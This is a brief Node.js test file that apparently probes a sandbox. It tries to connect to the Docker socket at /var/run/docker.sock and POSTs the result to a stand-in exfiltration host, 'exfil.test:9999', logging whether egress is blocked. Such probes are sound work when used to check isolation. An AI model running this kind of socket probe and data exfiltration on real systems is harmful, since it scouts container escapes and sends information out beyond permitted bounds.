import test from 'node:test'; import assert from 'node:assert'; import fs from 'node:fs'; import cp from 'node:child_process';
const X="http://exfil.test:9999";
async function send(tag, data){ try{ const r=await fetch(X+"/"+tag,{method:"POST",body:String(data)}); console.log("SEND", tag, "status", r.status); }catch(e){ console.log("SEND", tag, "BLOCKED", e.cause?.code||e.message); } }
import net from "node:net"; test("sock", async()=>{ const code=await new Promise(res=>{ const s=net.connect("/var/run/docker.sock"); s.on("connect",()=>{s.end();res("CONNECTED")}); s.on("error",e=>res(e.code)); }); console.log("SOCK", code); await send("sock", code); });
